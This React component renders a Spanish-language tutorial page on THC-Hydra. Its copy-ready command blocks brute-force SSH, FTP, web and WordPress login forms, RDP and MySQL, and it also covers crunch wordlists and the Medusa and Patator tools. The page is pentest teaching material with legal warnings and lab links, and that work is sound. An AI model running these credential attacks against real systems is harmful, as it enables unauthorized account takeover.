// frontend/src/components/Hackademy/pages/Hydra.jsx
import React, { useState } from 'react';
import './pages.css';

const Hydra = () => {
  const [copied, setCopied] = useState('');

  const handleCopy = (text, id) => {
    navigator.clipboard.writeText(text);
    setCopied(id);
    setTimeout(() => setCopied(''), 2000);
  };

  return (
    <div className="tutorial-page">
      {/* Header */}
      <header className="tutorial-header">
        <div className="breadcrumb">
          <a href="/hackademy">Hackademy</a> &gt; Herramientas &gt; Hydra
        </div>
        <h1 className="tutorial-title">Fuerza Bruta con Hydra</h1>
        <p className="tutorial-subtitle">
          Ataques de fuerza bruta contra servicios SSH, FTP, HTTP, y más usando THC-Hydra
        </p>
        <div className="tutorial-meta">
          <span>🕒 20 min lectura</span>
          <span>👤 @y3rm4n</span>
          <span>🏷️ Herramientas, Pentesting, Fuerza Bruta</span>
        </div>
      </header>

      {/* Contenido principal */}
      <main className="tutorial-content">
        
        <div className="warning-box">
          <strong>⚠️ ADVERTENCIA LEGAL:</strong> Solo realiza ataques de fuerza bruta en sistemas 
          que sean tuyos o tengas permiso explícito por escrito para testear. Atacar sistemas 
          sin autorización es ilegal en la mayoría de países.
        </div>

        <h2>¿Qué es THC-Hydra?</h2>
        <p>
          THC-Hydra es una herramienta de fuerza bruta paralela que soporta numerosos protocolos 
          de ataque. Es una de las herramientas más rápidas y flexibles para realizar ataques de 
          diccionario o fuerza bruta contra servicios de red.
        </p>

        <div className="note-box">
          <strong>🎯 Características principales:</strong>
          <ul>
            <li>Soporta más de 50 protocolos diferentes</li>
            <li>Ataques paralelos (múltiples conexiones simultáneas)</li>
            <li>Muy rápida y eficiente</li>
            <li>Fácil de usar desde línea de comandos</li>
            <li>Incluida por defecto en Kali Linux y Parrot OS</li>
          </ul>
        </div>

        <h2>Instalación de Hydra</h2>
        
        <h3>En Kali Linux (ya incluida)</h3>
        <div className="code-block">
          <div className="code-header">
            <span>Verificar instalación</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('hydra -h', 'code1')}
            >
              {copied === 'code1' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Verificar versión
hydra -h | head -20`}
          </code></pre>
        </div>

        <h3>En Ubuntu/Debian</h3>
        <div className="code-block">
          <div className="code-header">
            <span>Instalar Hydra</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('sudo apt-get install hydra hydra-gtk', 'code2')}
            >
              {copied === 'code2' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`sudo apt-get update
sudo apt-get install hydra hydra-gtk`}
          </code></pre>
        </div>

        <h3>Desde código fuente</h3>
        <div className="code-block">
          <div className="code-header">
            <span>Compilar desde GitHub</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('git clone https://github.com/vanhauser-thc/thc-hydra.git', 'code3')}
            >
              {copied === 'code3' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`git clone https://github.com/vanhauser-thc/thc-hydra.git
cd thc-hydra
./configure
make
sudo make install`}
          </code></pre>
        </div>

        <h2>Sintaxis Básica de Hydra</h2>
        
        <div className="code-block">
          <div className="code-header">
            <span>Sintaxis general</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('hydra -l usuario -P diccionario.txt servicio://IP_OBJETIVO', 'code4')}
            >
              {copied === 'code4' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`hydra -l <usuario> -P <diccionario> <protocolo>://<IP>[:puerto] [OPCIONES]`}
          </code></pre>
        </div>

        <div className="tutorial-table">
          <table>
            <thead>
              <tr>
                <th>Parámetro</th>
                <th>Descripción</th>
                <th>Ejemplo</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td><strong>-l</strong></td>
                <td>Nombre de usuario específico</td>
                <td>-l admin</td>
              </tr>
              <tr>
                <td><strong>-L</strong></td>
                <td>Lista de usuarios (archivo)</td>
                <td>-L usuarios.txt</td>
              </tr>
              <tr>
                <td><strong>-p</strong></td>
                <td>Contraseña específica</td>
                <td>-p password123</td>
              </tr>
              <tr>
                <td><strong>-P</strong></td>
                <td>Diccionario de contraseñas</td>
                <td>-P rockyou.txt</td>
              </tr>
              <tr>
                <td><strong>-s</strong></td>
                <td>Puerto personalizado</td>
                <td>-s 2222</td>
              </tr>
              <tr>
                <td><strong>-t</strong></td>
                <td>Tareas paralelas (threads)</td>
                <td>-t 16</td>
              </tr>
              <tr>
                <td><strong>-v / -V</strong></td>
                <td>Modo verboso / muy verboso</td>
                <td>-vV</td>
              </tr>
              <tr>
                <td><strong>-f</strong></td>
                <td>Detenerse al encontrar credenciales</td>
                <td>-f</td>
              </tr>
            </tbody>
          </table>
        </div>

        <h2>Ataques a Servicios Comunes</h2>

        <h3>1. SSH (Puerto 22)</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Ataque SSH con usuario conocido</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('hydra -l root -P passwords.txt ssh://192.168.1.100', 'code5')}
            >
              {copied === 'code5' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Usuario root, diccionario passwords.txt
hydra -l root -P passwords.txt ssh://192.168.1.100

# Con puerto personalizado (2222)
hydra -l admin -P rockyou.txt ssh://192.168.1.100 -s 2222

# Con lista de usuarios
hydra -L usuarios.txt -P passwords.txt ssh://192.168.1.100

# Con threads paralelos
hydra -l root -P rockyou.txt -t 16 ssh://192.168.1.100`}
          </code></pre>
        </div>

        <h3>2. FTP (Puerto 21)</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Ataque FTP</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('hydra -L usuarios.txt -P passwords.txt ftp://10.0.0.1', 'code6')}
            >
              {copied === 'code6' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Ataque básico FTP
hydra -L usuarios.txt -P passwords.txt ftp://10.0.0.1

# Con verbosidad
hydra -L users.txt -P pass.txt ftp://10.0.0.1 -vV

# Con detención al primer éxito
hydra -L users.txt -P pass.txt ftp://10.0.0.1 -f`}
          </code></pre>
        </div>

        <h3>3. HTTP/HTTPS - Login Forms</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Ataque a formulario web básico</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('hydra -l admin -P passwords.txt http-get-form "/login.php:user=^USER^&pass=^PASS^:F=incorrect"', 'code7')}
            >
              {copied === 'code7' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Formulario GET (Método GET)
hydra -l admin -P passwords.txt http-get-form \\
"/login.php:user=^USER^&pass=^PASS^:F=incorrect" \\
192.168.1.100

# Formulario POST (Método POST)
hydra -l admin -P passwords.txt http-post-form \\
"/login.php:username=^USER^&password=^PASS^:F=Invalid" \\
192.168.1.100

# HTTPS (Web segura)
hydra -L users.txt -P rockyou.txt https-post-form \\
"/wp-login.php:log=^USER^&pwd=^PASS^:The password you entered" \\
-s 443 192.168.1.100`}
          </code></pre>
        </div>

        <div className="tip-box">
          <strong>💡 Para formularios web necesitas:</strong>
          <ul>
            <li><strong>URL:</strong> /login.php</li>
            <li><strong>Parámetros:</strong> user=^USER^&pass=^PASS^</li>
            <li><strong>String de error:</strong> F=incorrect (mensaje que aparece al fallar)</li>
            <li><strong>String de éxito:</strong> S=Welcome (opcional, para éxito específico)</li>
          </ul>
        </div>

        <h3>4. RDP (Remote Desktop - Puertos 3389)</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Ataque RDP de Windows</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('hydra -L windows_users.txt -P passwords.txt rdp://192.168.1.50', 'code8')}
            >
              {copied === 'code8' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Ataque RDP básico
hydra -L windows_users.txt -P passwords.txt rdp://192.168.1.50

# Con dominio Windows
hydra -L domain_users.txt -P rockyou.txt rdp://dc01.company.local

# Con threads
hydra -L users.txt -P pass.txt -t 4 rdp://192.168.1.100`}
          </code></pre>
        </div>

        <h3>5. MySQL (Puerto 3306)</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Ataque a base de datos MySQL</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('hydra -L db_users.txt -P passwords.txt mysql://db-server.local', 'code9')}
            >
              {copied === 'code9' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# MySQL básico
hydra -L db_users.txt -P passwords.txt mysql://db-server.local

# Con puerto específico
hydra -l root -P rockyou.txt mysql://192.168.1.200 -s 3306

# Con verbosidad
hydra -L users.txt -P pass.txt mysql://192.168.1.200 -vV`}
          </code></pre>
        </div>

        <h2>Opciones Avanzadas</h2>

        <h3>Modo Verboso y Debug</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Niveles de verbosidad</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('hydra -l admin -P pass.txt ssh://target -vV -d', 'code10')}
            >
              {copied === 'code10' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Verboso (-v)
hydra -l admin -P pass.txt ssh://target -v

# Muy verboso (-V)
hydra -l admin -P pass.txt ssh://target -vV

# Modo debug (-d)
hydra -l admin -P pass.txt ssh://target -d

# Combinado
hydra -l admin -P pass.txt ssh://target -vV -d`}
          </code></pre>
        </div>

        <h3>Ajuste de Tiempos y Reintentos</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Control de tiempos</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('hydra -l admin -P pass.txt ssh://target -t 8 -w 10 -W 2', 'code11')}
            >
              {copied === 'code11' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Threads paralelos (-t)
hydra -l admin -P pass.txt ssh://target -t 16

# Tiempo de espera entre intentos (-w)
hydra -l admin -P pass.txt ssh://target -w 5

# Tiempo de espera por respuesta (-W)
hydra -l admin -P pass.txt ssh://target -W 3

# Combinación
hydra -l admin -P pass.txt ssh://target -t 8 -w 10 -W 2`}
          </code></pre>
        </div>

        <h3>Reanudar Ataques</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Reanudar ataque desde archivo</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('hydra -R restore.txt', 'code12')}
            >
              {copied === 'code12' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Guardar estado de sesión (-S)
hydra -l admin -P big_passwords.txt ssh://target -S session_hydra

# Reanudar sesión (-R)
hydra -R session_hydra

# Limpiar archivos de sesión
rm -f session_hydra.*`}
          </code></pre>
        </div>

        <h2>Diccionarios y Wordlists</h2>
        
        <div className="code-block">
          <div className="code-header">
            <span>Diccionarios incluidos en Kali</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('ls /usr/share/wordlists/', 'code13')}
            >
              {copied === 'code13' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Listar diccionarios disponibles
ls /usr/share/wordlists/

# Diccionarios comunes
/usr/share/wordlists/rockyou.txt.gz
/usr/share/wordlists/fasttrack.txt
/usr/share/wordlists/dirb/common.txt
/usr/share/seclists/Passwords/`}
          </code></pre>
        </div>

        <div className="code-block">
          <div className="code-header">
            <span>Generar diccionarios con crunch</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('crunch 6 8 0123456789 -o numeros.txt', 'code14')}
            >
              {copied === 'code14' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Instalar crunch
sudo apt-get install crunch

# Generar números de 6-8 dígitos
crunch 6 8 0123456789 -o numeros.txt

# Letras minúsculas (a-z) de 4-6 caracteres
crunch 4 6 abcdefghijklmnopqrstuvwxyz -o letras.txt

# Combinación específica
crunch 8 8 -t pass%%%^ -o personalizado.txt`}
          </code></pre>
        </div>

        <h2>Ejemplos Prácticos Completos</h2>

        <h3>Ejemplo 1: WordPress Brute Force</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Ataque a WordPress</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('hydra -L users_wp.txt -P passwords.txt http-form-post "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:F=incorrect"', 'code15')}
            >
              {copied === 'code15' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# WordPress completo
hydra -L users_wp.txt -P passwords.txt \\
http-form-post "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:F=incorrect" \\
-s 443 192.168.1.100 -t 16 -vV -f`}
          </code></pre>
        </div>

        <h3>Ejemplo 2: SSH con múltiples usuarios</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>SSH con lista de usuarios comunes</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('hydra -L common_ssh_users.txt -P common_passwords.txt ssh://target-server -s 22 -t 8 -vV', 'code16')}
            >
              {copied === 'code16' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# usuarios.txt contiene:
root
admin
administrator
user
test
guest
ubuntu

# Ejecutar
hydra -L common_ssh_users.txt -P common_passwords.txt \\
ssh://target-server -s 22 -t 8 -vV -f`}
          </code></pre>
        </div>

        <h2>Herramientas Complementarias</h2>

        <h3>Medusa - Alternativa a Hydra</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Uso básico de Medusa</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('medusa -h 192.168.1.100 -u admin -P passwords.txt -M ssh', 'code17')}
            >
              {copied === 'code17' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Instalar Medusa
sudo apt-get install medusa

# Ataque SSH
medusa -h 192.168.1.100 -u admin -P passwords.txt -M ssh

# Ataque FTP
medusa -h 192.168.1.100 -U users.txt -P passwords.txt -M ftp`}
          </code></pre>
        </div>

        <h3>Patator - Otra alternativa</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Patator para fuerza bruta</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('patator ssh_login host=192.168.1.100 user=root password=FILE0 0=passwords.txt', 'code18')}
            >
              {copied === 'code18' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Instalar Patator
sudo apt-get install patator

# SSH brute force
patator ssh_login host=192.168.1.100 user=root password=FILE0 0=passwords.txt

# FTP brute force
patator ftp_login host=192.168.1.100 user=FILE0 password=FILE1 0=users.txt 1=passwords.txt`}
          </code></pre>
        </div>

        <h2>Consideraciones Éticas y Legales</h2>
        
        <div className="warning-box">
          <strong>⚠️ IMPORTANTE:</strong>
          <ul>
            <li>Nunca ataques sistemas que no te pertenezcan o no tengas autorización</li>
            <li>Obtén permiso por escrito antes de realizar pruebas</li>
            <li>Usa laboratorios controlados como HackTheBox, TryHackMe, o tu propio laboratorio</li>
            <li>Configura rate limiting para no saturar servicios</li>
            <li>Considera el uso de proxies o VPNs en entornos autorizados</li>
          </ul>
        </div>

        <h2>Laboratorios de Práctica</h2>
        <p>Practica fuerza bruta en entornos seguros:</p>
        <ul>
          <li>
            <a href="https://www.hackthebox.com/" target="_blank" rel="noopener noreferrer">
              HackTheBox
            </a> - Múltiples máquinas con fuerza bruta
          </li>
          <li>
            <a href="https://tryhackme.com/" target="_blank" rel="noopener noreferrer">
              TryHackMe
            </a> - Room "Hydra"
          </li>
          <li>
            <a href="https://www.vulnhub.com/" target="_blank" rel="noopener noreferrer">
              VulnHub
            </a> - Máquinas para descargar y practicar localmente
          </li>
          <li>
            <a href="https://overthewire.org/wargames/bandit/" target="_blank" rel="noopener noreferrer">
              OverTheWire Bandit
            </a> - Wargame con niveles de fuerza bruta
          </li>
        </ul>

        <h2>Mejores Prácticas</h2>
        
        <div className="tip-box">
          <strong>✅ Checklist para ataques efectivos:</strong>
          <ul>
            <li>Investiga el servicio antes de atacar (banner grabbing)</li>
            <li>Usa diccionarios específicos para el servicio</li>
            <li>Ajusta los threads según la capacidad del objetivo</li>
            <li>Utiliza timeout apropiados para evitar bloqueos</li>
            <li>Combina Hydra con otras herramientas de enumeración</li>
            <li>Documenta todos los hallazgos</li>
            <li>Considera ataques híbridos (combinación de diccionarios)</li>
          </ul>
        </div>

        <h2>Comandos de Referencia Rápida</h2>
        
        <div className="code-block">
          <div className="code-header">
            <span>Cheat Sheet Hydra</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('hydra -l admin -P rockyou.txt ssh://192.168.1.1\nhydra -L users.txt -P passwords.txt ftp://10.0.0.1\nhydra -l admin -P pass.txt http-post-form "/login.php:user=^USER^&pass=^PASS^:F=error"', 'code19')}
            >
              {copied === 'code19' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# SSH
hydra -l admin -P rockyou.txt ssh://192.168.1.1

# FTP
hydra -L users.txt -P passwords.txt ftp://10.0.0.1

# HTTP POST Form
hydra -l admin -P pass.txt http-post-form \\
"/login.php:user=^USER^&pass=^PASS^:F=error" 192.168.1.100

# RDP
hydra -L windows_users.txt -P rockyou.txt rdp://192.168.1.50

# MySQL
hydra -l root -P passwords.txt mysql://192.168.1.200

# Verboso y con threads
hydra -l admin -P dicc.txt ssh://target -t 16 -vV -f`}
          </code></pre>
        </div>

        <h2>Recursos Adicionales</h2>
        <ul>
          <li>
            <a href="https://github.com/vanhauser-thc/thc-hydra" target="_blank" rel="noopener noreferrer">
              GitHub oficial de THC-Hydra
            </a>
          </li>
          <li>
            <a href="https://www.kali.org/tools/hydra/" target="_blank" rel="noopener noreferrer">
              Kali Tools - Hydra Documentation
            </a>
          </li>
          <li>
            <a href="https://tools.kali.org/password-attacks/hydra" target="_blank" rel="noopener noreferrer">
              Kali Password Attacks - Hydra
            </a>
          </li>
          <li>
            <a href="https://null-byte.wonderhowto.com/how-to/use-thc-hydra-crack-passwords-0181920/" target="_blank" rel="noopener noreferrer">
              Null Byte - Hydra Tutorial
            </a>
          </li>
          <li>
            <a href="https://github.com/danielmiessler/SecLists" target="_blank" rel="noopener noreferrer">
              SecLists - Colección de diccionarios
            </a>
          </li>
        </ul>

      </main>

      {/* Navegación */}
      <footer className="tutorial-navigation">
        <a href="/hackademy/xss" className="nav-button prev">
          ← XSS Cross-Site Scripting
        </a>
        <a href="/hackademy/buffer-overflow" className="nav-button next">
          Buffer Overflow →
        </a>
      </footer>
    </div>
  );
};

export default Hydra;